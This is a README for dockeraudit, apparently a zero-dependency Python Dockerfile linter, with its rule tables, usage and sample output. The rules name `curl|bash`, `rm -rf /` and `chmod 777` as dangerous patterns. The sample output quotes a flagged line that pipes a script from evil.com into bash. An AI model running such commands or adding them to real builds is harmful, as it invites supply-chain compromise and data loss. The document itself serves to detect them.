# dockeraudit

**Dockerfile Security & Best Practices Auditor** — A zero-dep Python alternative to hadolint.

30 rules covering security, image size, reproducibility, and Docker best practices. No Haskell runtime. No Go binary. No npm install. Just Python.

## Why?

hadolint is excellent but requires a Haskell binary. dockadvisor is Go. dockerfilelint is Node.js. If your CI environment has Python (most do), you shouldn't need to install another runtime just to lint Dockerfiles.

## Install

```bash
curl -O https://raw.githubusercontent.com/kriskimmerle/dockeraudit/main/dockeraudit.py
chmod +x dockeraudit.py
```

Requires Python 3.9+. No pip install needed.

## Usage

```bash
# Audit Dockerfile in current directory
python3 dockeraudit.py

# Audit specific file
python3 dockeraudit.py path/to/Dockerfile

# Show fix suggestions
python3 dockeraudit.py --verbose

# CI mode (exit 1 if below grade B)
python3 dockeraudit.py --check B

# JSON output
python3 dockeraudit.py --json

# Only errors
python3 dockeraudit.py --severity ERROR

# Skip rules
python3 dockeraudit.py --ignore DF009,DF013
```

## Rules (30)

### Security
| ID | Severity | Description |
|----|----------|-------------|
| DF005 | ERROR | `curl\|bash` in RUN (supply chain risk) |
| DF006 | ERROR | Secrets/credentials in ENV or ARG |
| DF018 | ERROR | Dangerous commands (`rm -rf /`, `chmod 777`) |
| DF003 | WARNING | No USER instruction (runs as root) |
| DF019 | WARNING | sudo in RUN (already root) |

### Reproducibility
| ID | Severity | Description |
|----|----------|-------------|
| DF001 | ERROR | Base image uses `:latest` tag |
| DF002 | ERROR | Base image has no tag |
| DF012 | WARNING | pip install without pinned versions |
| DF028 | WARNING | Mutable version tag (e.g., `python:3` vs `python:3.12.1`) |

### Image Size
| ID | Severity | Description |
|----|----------|-------------|
| DF007 | WARNING | apt-get install without cleanup |
| DF010 | WARNING | Too many RUN layers |
| DF020 | INFO | Large base image (full OS instead of slim/alpine) |
| DF011 | INFO | pip install without `--no-cache-dir` |
| DF025 | INFO | chmod in separate layer (doubles file size) |

### Best Practices
| ID | Severity | Description |
|----|----------|-------------|
| DF004 | WARNING | ADD instead of COPY for local files |
| DF014 | ERROR | Multiple ENTRYPOINT (only last takes effect) |
| DF016 | WARNING | WORKDIR with relative path |
| DF017 | WARNING | `COPY .` copies entire context |
| DF022 | INFO | MAINTAINER deprecated |
| DF009 | INFO | Missing HEALTHCHECK |

[Full list: `dockeraudit --list-rules`]

## Example Output

**Bad Dockerfile:**
```
dockeraudit — Dockerfile Security Auditor

  Grade: F (0/100)
  Findings: 5 error, 9 warning, 7 info

  Dockerfile
    ✖ [DF002] Base image has no tag (defaults to :latest): python :3
    ✖ [DF005] Supply chain risk: curl piped to shell :8
      → curl https://evil.com/install.sh | bash
    ✖ [DF006] Potential secret in ENV: API_KEY=sk-1234... :13
    ▲ [DF003] No USER instruction — container runs as root :1
    ▲ [DF007] apt-get install without cache cleanup :6
    ▲ [DF012] Unpinned pip packages: flask, requests, boto3 :10
```

**Good Dockerfile:**
```
dockeraudit — Dockerfile Security Auditor

  Grade: A+ (100/100)
  Findings: none

  ✓ No issues found in Dockerfile
```

## CI Integration

```yaml
# GitHub Actions
- name: Audit Dockerfile
  run: python3 dockeraudit.py --check B --no-color
```

```yaml
# GitLab CI
dockerfile-audit:
  script:
    - python3 dockeraudit.py --check B --no-color
```

## Multi-Stage Build Aware

dockeraudit understands multi-stage builds:
- Tracks USER across stages
- Checks each FROM instruction independently
- Handles `--from=builder` in COPY

## vs hadolint

| Feature | dockeraudit | hadolint |
|---------|-------------|----------|
| Language | Python | Haskell |
| Dependencies | None | Haskell runtime |
| Rules | 30 | ~80 |
| ShellCheck integration | No | Yes |
| A-F Grading | Yes | No |
| JSON output | Yes | Yes |
| CI mode | Yes (grade threshold) | Yes (exit code) |
| Install | `curl` one file | Binary download or Docker |

hadolint has more rules and ShellCheck integration. dockeraudit is easier to install and sufficient for most Dockerfile auditing needs.

## License

MIT
